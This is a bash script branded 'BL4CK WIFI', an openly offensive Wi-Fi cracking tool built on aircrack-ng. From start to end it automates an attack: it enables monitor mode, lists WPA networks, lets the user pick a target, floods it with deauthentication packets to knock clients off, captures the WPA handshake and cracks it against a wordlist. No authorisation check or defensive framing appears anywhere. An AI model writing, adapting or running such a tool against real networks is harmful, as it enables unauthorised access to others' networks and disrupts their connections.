#!/bin/bash

RED='\033[1;31m'
GREEN='\033[1;32m'
YELLOW='\033[1;33m'
NC='\033[0m'

mkdir -p logs captures

banner() {
  clear
  echo -e "${RED}"
  echo "╔═══════════════════════════════════════════════╗"
  echo "║             BL4CK WIFI v1.0.3                ║"
  echo "╚═══════════════════════════════════════════════╝"
  echo -e "${YELLOW}➤ Wi-Fi CRACKING TOOL  - By WH04M1${NC}\n"
}

select_interface() {
  echo -e "${YELLOW}Available Interfaces:${NC}"
  interfaces=($(ip link show | grep -E '^[0-9]+: ' | awk -F: '{print $2}' | grep -v lo | sed 's/@.*//'))
  for i in "${!interfaces[@]}"; do
    echo "  $((i+1))) ${interfaces[$i]}"
  done

  echo -en "${YELLOW}➤ Choose interface number: ${NC}"
  read iface_num

  if ! [[ "$iface_num" =~ ^[0-9]+$ ]] || [ "$iface_num" -le 0 ] || [ "$iface_num" -gt "${#interfaces[@]}" ]; then
    echo -e "${RED}[✘] Invalid selection. Exiting.${NC}"
    exit 1
  fi

  iface="${interfaces[$((iface_num-1))]}"

  if [[ "$iface" == *"mon"* ]]; then
    mon_iface="$iface"
    echo -e "${GREEN}[✔] Using existing monitor interface: $mon_iface${NC}"
  else
    echo -e "${YELLOW}➤ Enabling monitor mode on $iface...${NC}"
    sudo airmon-ng start "$iface" > /dev/null 2>&1
    mon_iface="${iface}mon"
    echo -e "${GREEN}[✔] Monitor mode enabled on $mon_iface${NC}"
  fi
  sleep 1
}

scan_networks() {
  banner
  echo -e "${YELLOW}➤ Scanning networks. Press Ctrl+C to stop...${NC}"
  logfile="logs/scan_$(date +%F_%H-%M-%S)"
  sudo timeout 30s airodump-ng --write "$logfile" --output-format csv "$mon_iface"
  csv_file="${logfile}-01.csv"

  if [ ! -f "$csv_file" ]; then
    echo -e "${RED}[✘] Scan failed or no networks found.${NC}"
    cleanup
    exit 1
  fi

  echo -e "${GREEN}[✔] Scan complete. Available Networks:${NC}"
  echo -e "${YELLOW}NUM  ESSID                BSSID              CH   PWR   CLIENTS${NC}"

  mapfile -t global_list < <(awk -F',' 'NR>1 && $14 != "" && ($6 ~ /WPA/) {print NR","$14","$1","$4","$9","$7}' "$csv_file")

  for i in "${!global_list[@]}"; do
    IFS=',' read -r line_num essid bssid ch pwr clients <<< "${global_list[$i]}"
    printf "%-4s %-20s %-18s %-4s %-6s %-7s\n" "$((i+1))" "$essid" "$bssid" "$ch" "$pwr" "$clients"
  done
}

select_network() {
  echo -en "${YELLOW}➤ Enter network number to target: ${NC}"
  read net_num

  if ! [[ "$net_num" =~ ^[0-9]+$ ]] || [ "$net_num" -le 0 ] || [ "$net_num" -gt "${#global_list[@]}" ]; then
    echo -e "${RED}[✘] Invalid selection. Exiting.${NC}"
    cleanup
    exit 1
  fi

  IFS=',' read -r line_num essid bssid ch pwr clients <<< "${global_list[$((net_num-1))]}"
  echo -e "${GREEN}[✔] Selected: $essid ($bssid) on channel $ch${NC}"
}

handshake_attack() {
  echo -en "${YELLOW}➤ Enter path to wordlist: ${NC}"
  read wordlist

  if [ ! -f "$wordlist" ]; then
    echo -e "${RED}[✘] Wordlist not found. Exiting.${NC}"
    cleanup
    exit 1
  fi

  echo -e "${YELLOW}➤ Capturing handshake for $essid...${NC}"

  sudo iwconfig "$mon_iface" channel "$ch"
  cap_file="captures/${essid// /_}"

  sudo timeout 60s airodump-ng --bssid "$bssid" -c "$ch" --ignore-negative-one -w "$cap_file" "$mon_iface" &
  airodump_pid=$!
  sleep 5

  echo -e "${YELLOW}➤ Sending deauthentication packets...${NC}"
  for i in {1..5}; do
    sudo aireplay-ng --deauth 10 -a "$bssid" "$mon_iface"
    sleep 5
  done

  echo -e "${CYAN}➤ Waiting for handshake...${NC}"
  for i in {1..30}; do
    if sudo aircrack-ng "$cap_file-01.cap" | grep -q "Handshake with"; then
      echo -e "${GREEN}[✔] Handshake captured! Stopping...${NC}"
      sudo kill "$airodump_pid"
      break
    fi
    sleep 2
  done

  if [ ! -f "$cap_file-01.cap" ]; then
    echo -e "${RED}[✘] Capture file not found. Exiting.${NC}"
    cleanup
    exit 1
  fi

  echo -e "${YELLOW}➤ Cracking handshake with wordlist...${NC}"
  sudo aircrack-ng -a2 -w "$wordlist" "$cap_file-01.cap"

  echo -en "${YELLOW}➤ Try another wordlist? (y/n): ${NC}"
  read try

  if [[ "$try" == "y" ]]; then
    handshake_attack
  else
    echo -e "${GREEN}[✔] Done. Exiting.${NC}"
    cleanup
    exit 0
  fi
}

cleanup() {
  echo -e "${YELLOW}➤ Cleaning up...${NC}"
  sudo airmon-ng stop "$mon_iface" > /dev/null 2>&1
  sudo service NetworkManager restart > /dev/null 2>&1
  echo -e "${GREEN}[✔] Monitor mode stopped. NetworkManager restarted.${NC}"
}

main() {
  banner
  select_interface
  scan_networks
  select_network
  handshake_attack
}

trap cleanup EXIT
main
